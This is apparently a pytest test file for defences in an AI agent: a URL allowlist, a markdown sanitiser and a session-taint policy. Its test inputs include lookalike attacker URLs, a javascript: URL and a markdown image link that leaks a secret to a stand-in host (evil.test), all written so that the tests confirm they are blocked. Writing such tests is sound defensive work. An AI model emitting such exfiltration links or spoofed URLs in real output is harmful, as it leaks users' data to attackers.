from helpers import load

ex = load(__file__)

import pytest

ALLOWED = {"ourcompany.example"}


@pytest.mark.parametrize("url", ["https://ourcompany.example/a?b=c", "https://docs.OurCompany.example/x"])
def test_good_urls(url):
    assert ex.safe_url(url, ALLOWED)


@pytest.mark.parametrize("url", [
    "http://ourcompany.example", "https://ourcompany.example.evil.test", "https://evilourcompany.example",
    "https://ourcompany.example@evil.test/", "https://ourcompany.example:8443/", "javascript:alert(1)", "//ourcompany.example", "", "https://[bad",
])
def test_lookalikes_are_rejected(url):
    assert not ex.safe_url(url, ALLOWED)


def test_images_cannot_leak_data():
    md = "Done ![logo](https://evil.test/?d=SECRET) see [docs](https://docs.ourcompany.example/x) or [this](https://evil.test)"
    assert ex.sanitise(md, ALLOWED) == "Done logo see [docs](https://docs.ourcompany.example/x) or this"
    assert "SECRET" not in ex.sanitise('![x](https://evil.test/?d=SECRET "title")', ALLOWED)


def test_taint_is_permanent():
    s = ex.Session({"search": "read", "send_email": "write"})
    assert s.decide("send_email") == "allow"
    assert s.read("a web page", trusted=False) == "a web page"
    s.read("our own manual", trusted=True)
    assert s.decide("send_email") == "ask"
    assert s.decide("search") == "allow"
    assert s.decide("rm") == "deny"
